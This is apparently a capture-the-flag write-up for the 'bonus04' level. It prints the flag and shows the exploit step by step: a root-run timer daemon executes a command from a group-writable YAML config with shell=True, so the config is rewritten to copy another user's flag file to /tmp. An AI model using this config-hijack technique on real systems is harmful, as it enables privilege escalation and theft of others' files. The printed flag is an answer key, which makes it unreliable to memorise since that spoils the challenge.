# bonus04

Flag: `oo0eoaiia5ei8oo9xasah2ihu`

**Step 1.** Read the daemon source and the config file:

```bash
head -60 /opt/snowcrash/bonus04/juanita.py
systemctl list-timers | grep juanita
ls -la /etc/juanita/config.yaml
```

**What we find.** `juanita.py` runs from a systemd timer as
`flagbonus04`, loads `/etc/juanita/config.yaml` with `yaml.safe_load`,
then executes `services.executor.command` through
`subprocess.run(command, shell=True)`. The YAML is writable by group
`juanita_grp`, which we are in.

**Step 2.** Replace only the executor command with a shell payload:

```bash
python3 - <<'PY'
p = "/etc/juanita/config.yaml"
s = open(p).read()
s = s.replace('command: "/bin/true"',
              'command: "cat /home/flagbonus04/.flag > /tmp/fb04; chmod 644 /tmp/fb04"')
open(p, "w").write(s)
PY
```

**Step 3.** Wait for the next timer tick and read:

```bash
sleep 65
cat /tmp/fb04
# oo0eoaiia5ei8oo9xasah2ihu
```
